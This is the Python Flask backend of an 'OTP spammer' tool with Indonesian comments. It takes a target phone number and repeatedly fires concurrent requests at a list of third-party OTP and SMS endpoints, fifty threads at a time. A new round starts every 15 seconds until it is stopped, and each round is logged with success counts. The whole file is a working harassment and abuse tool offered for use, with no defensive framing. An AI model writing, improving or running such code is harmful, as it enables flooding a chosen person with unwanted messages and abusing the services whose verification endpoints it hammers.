#!/usr/bin/env python3
# app.py - OTP Spammer Backend
# Author: GILZZ

from flask import Flask, request, jsonify, render_template
from flask_cors import CORS
import threading
import time
import re
from concurrent.futures import ThreadPoolExecutor, as_completed

from targets import TARGETS
from handlers import process_target
from utils import normalize, get_public_ip

app = Flask(__name__)
CORS(app)

# ================================================================
# DATA GLOBAL
# ================================================================

spam_data = {
    'running': False,
    'target': '',
    'total_api': len(TARGETS),
    'sent': 0,
    'success': 0,
    'failed': 0,
    'logs': [],
    'stop_flag': False,
    'round_count': 0
}

# ================================================================
# FUNGSI KIRIM SEMUA API - SERENTAK
# ================================================================

def send_all_apis(target):
    target62 = normalize(target)
    if not target62:
        return
    
    ip = get_public_ip()
    total = len(TARGETS)
    
    def process_one(api, idx):
        try:
            name = api.get('name', 'Unknown')
            number_fmt = api.get('number_fmt', lambda x: x)
            number = number_fmt(target62)
            
            result = process_target(api, target62, ip, idx, total)
            
            with threading.Lock():
                spam_data['sent'] += 1
                if result:
                    spam_data['success'] += 1
                    status = 'SUCCESS'
                else:
                    spam_data['failed'] += 1
                    status = 'FAIL'
                
                spam_data['logs'].append({
                    'time': time.strftime('%H:%M:%S'),
                    'name': name,
                    'status': status
                })
                
                if len(spam_data['logs']) > 200:
                    spam_data['logs'] = spam_data['logs'][-200:]
            
            return result
            
        except Exception as e:
            with threading.Lock():
                spam_data['sent'] += 1
                spam_data['failed'] += 1
                spam_data['logs'].append({
                    'time': time.strftime('%H:%M:%S'),
                    'name': api.get('name', 'Unknown'),
                    'status': f'ERROR: {str(e)[:30]}'
                })
            return False
    
    # 🔥 KIRIM SEMUA API SEKALIGUS (SERENTAK)
    with ThreadPoolExecutor(max_workers=50) as executor:
        futures = []
        for idx, api in enumerate(TARGETS, 1):
            if spam_data['stop_flag']:
                break
            futures.append(executor.submit(process_one, api, idx))
        
        for future in as_completed(futures):
            if spam_data['stop_flag']:
                for f in futures:
                    f.cancel()
                break
            try:
                future.result()
            except:
                pass

# ================================================================
# LOOP SPAM (SETIAP 15 DETIK) - STOP 1 KLIK
# ================================================================

def spam_loop(target):
    spam_data['running'] = True
    spam_data['stop_flag'] = False
    spam_data['round_count'] = 0
    
    while not spam_data['stop_flag']:
        spam_data['round_count'] += 1
        spam_data['logs'].append({
            'time': time.strftime('%H:%M:%S'),
            'name': 'SYSTEM',
            'status': f'ROUND {spam_data["round_count"]} - MULAI'
        })
        
        send_all_apis(target)
        
        # 🔥 CEK STOP SETELAH PENGIRIMAN
        if spam_data['stop_flag']:
            break
        
        # 🔥 TUNGGU 15 DETIK (dengan pengecekan stop setiap detik)
        for _ in range(15):
            if spam_data['stop_flag']:
                break
            time.sleep(1)
    
    spam_data['running'] = False
    spam_data['logs'].append({
        'time': time.strftime('%H:%M:%S'),
        'name': 'SYSTEM',
        'status': 'STOPPED'
    })

# ================================================================
# ROUTE HALAMAN
# ================================================================

@app.route('/')
def index():
    return render_template('index.html')

# ================================================================
# API START
# ================================================================

@app.route('/api/start', methods=['POST'])
def start_spam():
    if spam_data['running']:
        return jsonify({'error': 'Spam sudah berjalan!'})
    
    data = request.json
    target = data.get('target', '').strip()
    
    if not target:
        return jsonify({'error': 'Nomor target tidak boleh kosong!'})
    
    target = re.sub(r'[^0-9]', '', target)
    if target.startswith('0'):
        target = '62' + target[1:]
    
    spam_data['target'] = target
    spam_data['sent'] = 0
    spam_data['success'] = 0
    spam_data['failed'] = 0
    spam_data['logs'] = []
    spam_data['stop_flag'] = False
    spam_data['round_count'] = 0
    
    thread = threading.Thread(target=spam_loop, args=(target,))
    thread.daemon = True
    thread.start()
    
    return jsonify({'message': 'Spam dimulai!', 'status': 'running'})

# ================================================================
# API STOP - 1 KLIK LANGSUNG
# ================================================================

@app.route('/api/stop', methods=['POST'])
def stop_spam():
    spam_data['stop_flag'] = True
    return jsonify({'message': 'Spam dihentikan!', 'status': 'stopped'})

# ================================================================
# API STATUS
# ================================================================

@app.route('/api/status')
def get_status():
    return jsonify({
        'running': spam_data['running'],
        'target': spam_data['target'],
        'total_api': spam_data['total_api'],
        'sent': spam_data['sent'],
        'success': spam_data['success'],
        'failed': spam_data['failed'],
        'round': spam_data['round_count'],
        'logs': spam_data['logs'][-50:]
    })

# ================================================================
# MAIN
# ================================================================

if __name__ == '__main__':
    print("""
GILZZ OTP SPAMMER API SERVER
Open: http://localhost:1515
CTRL+C to stop
""")
    app.run(host='0.0.0.0', port=1515, debug=False, threaded=True)